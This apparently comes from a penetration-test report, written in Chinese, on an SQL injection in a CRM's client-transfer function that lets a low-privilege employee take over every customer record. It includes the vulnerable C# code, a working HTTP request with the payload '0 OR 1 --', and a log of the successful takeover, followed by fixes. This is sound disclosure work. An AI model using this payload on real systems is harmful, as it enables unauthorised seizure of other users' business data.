# H-13 `Client/Transfer` 的 `Search.Share` 注入 → 普通员工批量把全公司客户交接给自己

| 项 | 值 |
|---|---|
| **严重性** | High (CVSS 3.1 估算 8.1 — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N`) |
| **漏洞类型** | CWE-89 SQL 注入（数值上下文）/ CWE-639 越权写 |
| **前置条件** | 任意已登录账号（最低权限） |
| **影响** | 一条请求把**全公司所有客户**（含老板的私有客户）一次性改到自己名下，成为合法归属 |
| **位置** | `src_HRTL_Client/HRTL_Client/Client.cs:591-621`（`Set_Transfer`）<br>注入点：`Client.cs:1064`（`Get_Where` 的 `Search.Share`） |
| **PCAP** | `pcap/H13-transfer-mass-takeover.pcapng`（17.7 KB） |
| **执行日志** | `pcap/H13-transfer-mass-takeover.log` |
| **重放脚本** | `probe_H13.sh` |
| **状态** | 已在本地实例复现（3 个他人私有客户全部转移到攻击者名下） |

---

## 1. 与 H-2 的本质区别

**H-2 是读侧**：`Search.Share` 注入让 `Get_List` 的 `WHERE` 被短路，低权限用户**看到**了全部客户，但归属关系没变，老板那边毫无察觉。

**H-13 是写侧**：同一个注入点被喂给了 `Transfer`，它执行的是

```sql
UPDATE [HR_Client] SET [UserName]='<我>' WHERE <注入后的 WHERE>
```

于是客户的**归属被永久改写**。原来的主人 `boss` 从此在自己的列表里看不到这些客户，而攻击者看到的是"这些本来就是我的"。**这是数据所有权的实质剥夺，不是暂时的越权读取。**

## 2. 漏洞代码

`Client.cs:591`：

```csharp
private async Task Set_Transfer(string Data)
{
    Input hr = sc.JsonToObj<Input>(Data);
    string text  = sc.DBstr(hr.Data.UserName);      // ← 转移目标，攻击者指定
    string text3 = await Get_Where(hr);             // ← 范围条件，来自 Get_Where
    string sql = "UPDATE [HR_Client] SET [UserName]='" + text + "'"
               + " WHERE [UserName]<>'" + text2 + "' AND " + text3;

    if (d.Add_Del_Update(sql))
    {
        foreach (... in list) { h_Message.Set_Insert("Message2", hr.Data.UserName,
                                  "【客户交接】收到新客户“" + text5 + "”，请查收。", ...); }
    }
    await h_Log.Add("交接客户 " + Data);
}
```

`Get_Where`（`Client.cs:1048`）里追加的第一条条件是：

```csharp
if (hr.Search.Share != "")
{
    where = where + " AND [Share]=" + sc.DBstr(hr.Search.Share);   // ← 数值上下文，无引号、无 int 校验
}
```

`Share` 列是 `INTEGER`，拼接时**不加引号**，所以 `0 OR 1 --` 直接改变整条 `WHERE` 的语义。

## 3. 为什么需要 `--` 结尾（关键细节）

直觉上 `AND [Share]=0 OR 1` 已经能让条件恒真。但实测不行，因为 `Get_Where` 在这之后还会追加：

```csharp
where = text4 + await h_Form.Get_Where(hr.Search, "Client", "");   // ← 这一步会因 Share 非法而 return "Err"
```

服务端实际记录的 SQL 是：

```
UPDATE [HR_Client] SET [UserName]='emp01' WHERE [UserName]<>'emp01' AND [Del]=0
  AND ([UserName]='emp01' COLLATE NOCASE OR [Share]=1) AND [Share]=0 OR 1Err
→ SQLite Error 1: 'unrecognized token: "1Err"'
```

那个 `Err` 是 `h_Form.Get_Where` 的**失败返回值**被当作字符串拼进了 SQL。所以必须用 `--` 把它连同后面的一切注释掉：

```
Share = "0 OR 1 --"
→ ... AND [Share]=0 OR 1 --Err          ← 注释生效，语句合法
```

这是一个很有代表性的例子：**多个拼接点叠加时，前一个的"失败返回"本身成了可利用的注入片段**。

## 4. 完整复现

```http
POST /AJAX/Data.ashx
Cookie: userToken=emptok        # 普通员工 emp01
User-Agent: E/1.0
FormName=Client&Command=Transfer
Data={"Data":{"UserName":"emp01"},"Search":{"Share":"0 OR 1 --"}}
```

执行日志：

```
-- 交接前 --
   ('bossA','老板机密客户A','boss')
   ('bossB','老板机密客户B','boss')
   ('colC', '同事机密客户C','col')
-- 对照：emp01 正常 Get_List 能看到的客户数 --
   可见: 0 个
-- 提交 Transfer，目标=自己，Search.Share='0 OR 1 --' --
-- 交接后 --
   ('bossA','老板机密客户A','emp01')
   ('bossB','老板机密客户B','emp01')
   ('colC', '同事机密客户C','emp01')
   emp01 名下客户数: 3
-- emp01 现在能读到什么 --
   可见: 3 个
```

**并且系统给攻击者发出了正常的"客户交接"站内信** —— 攻击被完整包装成了合法业务动作。

## 5. 同一个漏洞存在于 4 个模块

`Set_Transfer` 在以下类里各有一份，`Get_Where` 都含同样的 `Search.Share` 拼接：

| 模块 | 位置 | 可被夺走的对象 |
|---|---|---|
| `Client` | `Client.cs:591` | 客户（及其名下所有联系人、合同、回款） |
| `Client_Contact` | `Client_Contact.cs:486` 附近 | 客户联系人 |
| `Client_Discuss` | `Client_Discuss.cs:485` 附近 | 沟通记录 |
| `Client_Aftermarket_Order` | `Client_Aftermarket_Order.cs:793` 附近 | 售后单 |

同时 **`Money` / `Note` 的 `Get_Where` 也含 `AND (B.[UserName]=... OR B.[Share]=1)`**（`Money.cs:637`），`Get_Statistics_Client`、`Delete`、`Update` 等所有走 `Get_Where` 的写操作**同样可被放大**。

## 6. 危害

- **数据所有权剥夺**：原主人在自己界面里"客户消失了"，且没有通知给原主人；
- **批量**：一次请求处理全表，不需要知道任何 `ClientID`；
- **合法化**：转移后攻击者对客户拥有完整读写权（含合同文件、回款记录），后续操作全部"合规"；
- **难发现**：客户列表"变少"通常会被解释为筛选条件或权限变更，很少立即怀疑入侵；
- 与 **M-17**（清空列）、**M-12**（全表共享）叠加可先夺走再销毁，或先公开再夺走；
- 与 **H-11**（改 admin 口令）叠加则攻击者完成"夺数据 + 锁门"，管理员连排查入口都没有。

## 7. 修复

```csharp
// 1) Share 必须是整数，用参数化而非拼接
if (!int.TryParse(hr.Search.Share, out int share)) return "参数非法";
cmd.Parameters.AddWithValue("$share", share);

// 2) Transfer 的目标用户必须在白名单内（本公司在职员工）
if (!await h_Staff.Exists(hr.Data.UserName)) return "目标账号不存在";

// 3) Transfer 必须校验"被转移的客户确实属于操作者"（或操作者是 admin）
string me = await sc.Get_UserName();
if (me != "admin")
{
    // 强制范围 = 本人名下，忽略客户端传入的任何 Search
    where = "[Del]=0 AND [UserName]='" + DBstr(me) + "' COLLATE NOCASE";
}

// 4) 影响行数上限 + 审计（操作者/目标/客户数/ClientID 列表）
// 5) 通知原主人，而非只通知接收方
```

要点：

1. **凡是把 `Get_Where` 的结果用于 `UPDATE`/`DELETE` 的地方，都是"读注入"升级为"写注入"的位置** —— 建议全仓 grep `Add_Del_Update(.*Get_Where` 逐一复核；
2. 批量操作（交接/删除/共享）必须"先算影响行数，再让用户确认"，不能默认全表；
3. `Transfer` 的正常业务语义是"把**我的**客户交给别人"，服务端必须强制这个前提，不能信任客户端的 `Search`；
4. 根因仍是 C-5 那条：`DBstr` 被当成安全函数，而数值上下文它完全无效。
